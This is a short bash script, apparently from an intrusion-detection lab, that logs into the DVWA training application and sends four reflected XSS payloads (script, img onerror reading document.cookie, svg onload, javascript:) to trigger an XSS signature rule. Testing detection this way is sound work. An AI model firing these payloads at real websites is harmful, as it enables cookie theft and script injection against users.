#!/bin/bash
# XSS réfléchi sur DVWA -> R5 (signature XSS).
source /scripts/common.sh
dvwa_login
PAYLOADS=(
  "<script>alert(1)</script>"
  "<img src=x onerror=alert(document.cookie)>"
  "<svg onload=alert(1)>"
  "javascript:alert(1)"
)
for p in "${PAYLOADS[@]}"; do
  log "XSS : $p"
  curl -s -o /dev/null -b "$COOKIES" -G "$DVWA/vulnerabilities/xss_r/" --data-urlencode "name=$p"
  sleep 0.5
done
log "terminé"
